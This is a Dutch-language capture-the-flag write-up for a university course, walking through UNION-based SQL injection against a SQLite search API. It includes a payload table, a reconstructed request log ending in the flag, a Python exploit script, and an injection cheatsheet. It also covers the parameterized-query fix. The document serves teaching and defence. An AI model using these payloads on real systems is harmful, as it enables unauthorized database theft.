# SQL Injection — SQLite (UNION-based)

> **Alleen voor geautoriseerde oefeningen.** Gebruik dit op de CTF-servers van
> het vak (bv. `cns-test.idlab.uantwerpen.be`) of een eigen lokale kopie. Niet
> op systemen waarvoor je geen expliciete toestemming hebt.

Dit is de uitwerking van het type challenge **Catalogue**: een zoek-API die
alleen productnamen en -beschrijvingen toont, terwijl de flag elders in dezelfde
database staat. De bug is **string-concatenatie in de SQL-query**.

## 1. De kwetsbare query

De server bouwt waarschijnlijk zoiets:

```python
# KWETSBAAR — nooit zo doen
q = request.args["q"]
cur.execute("SELECT name, description FROM products WHERE name = '" + q + "'")
```

Jouw invoer komt *binnen* de SQL-string terecht. Zet je er een `'` in, dan breek
je uit de string en wordt de rest als SQL uitgevoerd. Twee feiten die je nodig
hebt voor UNION:

- De query geeft **2 kolommen** terug: `name`, `description`.
- De `description`-kolom accepteert tekst → daar laat je je buit in verschijnen.

## 2. Methodiek (stap voor stap)

| Stap | Payload (`q=`) | Wat je leert |
| --- | --- | --- |
| Injectie bevestigen | `'` | Een losse quote breekt de query → DB-fout = injecteerbaar. |
| Query begrijpen | `Widget'--` | Quote sluiten + `--` comment de rest weg → geldige query. |
| Alles dumpen | `' OR '1'='1` | `WHERE` altijd waar → alle rijen. |
| Kolomaantal | `' UNION SELECT NULL,NULL--` | Klopt het aantal → geen fout. Te veel/weinig → `SELECTs ... do not have the same number of result columns`. |
| Engine herkennen | `' UNION SELECT NULL,NULL FROM information_schema.tables--` | `no such table: information_schema.tables` → **géén** MySQL/Postgres → SQLite. |
| Tabellen opsommen | `' UNION SELECT name, NULL FROM sqlite_master WHERE type='table'--` | Namen van alle tabellen. |
| Kolommen opsommen | `' UNION SELECT name, NULL FROM pragma_table_info('secrets')--` | Kolomnamen van `secrets`. |
| Flag ophalen | `' UNION SELECT id, flag FROM secrets--` | De flag. |

Belangrijk bij UNION: **evenveel kolommen** als de originele `SELECT`, in dezelfde
volgorde, met compatibele types. Zet tekst (flag, tabelnaam) in de kolom die als
tekst getoond wordt, vul de rest met `NULL`.

## 3. Reconstructie van de Catalogue-sessie

Dit is wat je GET-requests achter elkaar deden (afgeleid uit de responses). De
endpoint is `GET /search?q=<payload>`; URL-encodeer spaties waar nodig.

| # | `q=` (URL-gedecodeerd) | HTTP | Response → conclusie |
| --- | --- | --- | --- |
| 1 | *(verkeerde methode/route)* | 405 | Method Not Allowed — endpoint/methode fout. |
| 2 | *(geen, `GET /`)* | 200 | Hint: "flag is in the database but the app never prints it." |
| 3 | `Widget` | 200 | Baseline: één product `Widget`. |
| 4 | `'` | 400 | `unrecognized token: "'"` → **injecteerbaar**, SQLite-foutstijl. |
| 5 | `Widget'--` | 200 | Quote gesloten, rest weg-gecomment → enkel `Widget`. Comment werkt. |
| 6 | `' OR '1'='1` | 200 | Alle producten (`Widget`, `Gadget`, `Sprocket`) → `WHERE` omzeild. |
| 7 | `' UNION SELECT name, description FROM--` | 400 | `no tables specified` → UNION zonder tabel. Kolomaantal (2) klopt wel. |
| 8 | `' UNION SELECT name,NULL FROM information_schema.tables--` | 400 | `no such table: information_schema.tables` → geen MySQL/PG. |
| 9 | …`schema.tables` / `tables` / `user_tables` (Oracle) | 400 | Allemaal `no such table` → **engine = SQLite**. |
| 10 | `' UNION SELECT name,NULL FROM sqlite_master WHERE type='table'--` | 200 | Extra "producten": `products`, `secrets` → **tabel `secrets` gevonden**. |
| 11 | `' UNION SELECT name,NULL FROM pragma_table_info('secrets')--` | 200 | Extra rijen `flag`, `id` → kolommen van `secrets`. |
| 12 | `' UNION SELECT id, flag, NULL FROM secrets--` | 400 | `near "NULL": syntax error` / kolomaantal fout → te veel kolommen. |
| 13 | `' UNION SELECT id, flag FROM secrets--` | 200 | 🏁 `{"description":"cns{union_select_reads_any_table}","name":1}` |

In rij 13 mapt `SELECT id, flag` op `(name, description)`: `id` (=1) verschijnt als
`name`, `flag` als `description`. Dat is waarom de flag in het beschrijvingsveld staat.

Jouw finale code (met `requests`):

```python
import requests
url = "http://cns-test.idlab.uantwerpen.be:50010"
r = requests.get(url + "/search?q='UNION SELECT id, flag FROM secrets--")
print(r.status_code, r.text)
# server-query wordt:  SELECT name, description FROM products WHERE name = ''UNION SELECT id, flag FROM secrets--'
# name = ''  (matcht niets)  ⇒  enkel de UNION-rij komt terug
```

> `'UNION` zonder spatie werkt omdat `''` een lege string is en `UNION` daarna als
> keyword wordt gelezen. `--` commentarieert de slot-quote `'` weg.

## 4. SQLite-cheatsheet voor injectie

| Doel | Payload-fragment |
| --- | --- |
| Injectie testen | `'`  of  `"` |
| Rest wegcommentariëren | `--` (spatie erna) of `/* */` |
| Altijd waar | `' OR 1=1--` |
| Kolomaantal (N) | `' UNION SELECT NULL,NULL,…--` ophogen tot geen fout |
| Welke kolom is tekst | zet een string in kolom i: `' UNION SELECT 'A',NULL--` |
| DB-versie | `' UNION SELECT sqlite_version(),NULL--` |
| Alle tabellen | `' UNION SELECT name,NULL FROM sqlite_master WHERE type='table'--` |
| CREATE van een tabel | `' UNION SELECT sql,NULL FROM sqlite_master WHERE name='secrets'--` |
| Kolommen van een tabel | `' UNION SELECT name,NULL FROM pragma_table_info('secrets')--` |
| Meerdere waarden in 1 cel | `' UNION SELECT group_concat(flag,'│'),NULL FROM secrets--` |
| Concateneren | `a || b`  (SQLite gebruikt `||`, niet `+`) |

Let op: SQLite heeft **geen** `information_schema`; de catalogus is `sqlite_master`
(alias `sqlite_schema` in nieuwere versies). Stacked queries (`; DROP …`) werken
in de meeste SQLite-bindings **niet** via één `execute()`.

## 5. Waarom het werkt — en de fix

De oorzaak is dat data (jouw `q`) en code (de SQL) door elkaar lopen. De fix is
**parameterized queries / prepared statements**: de driver stuurt de query en de
waarden apart, zodat invoer nooit als SQL wordt geïnterpreteerd.

```python
# VEILIG
cur.execute("SELECT name, description FROM products WHERE name = ?", (q,))
```

Aanvullend: minimale DB-rechten (de web-user hoeft `secrets` niet te kunnen lezen),
en geef geen ruwe DB-foutmeldingen terug aan de client (die lekken de engine en
tabelnamen — zie stap 4–9 hierboven).

## 6. Automatiseren

Zie [`sqli_solver.py`](sqli_solver.py): een algemene UNION-based solver die injectie
detecteert, kolomaantal bepaalt, de engine herkent (SQLite/Postgres/MySQL), tabellen
en kolommen opsomt en een doeltabel dumpt. Postgres-variant: [`README-postgres.md`](README-postgres.md).
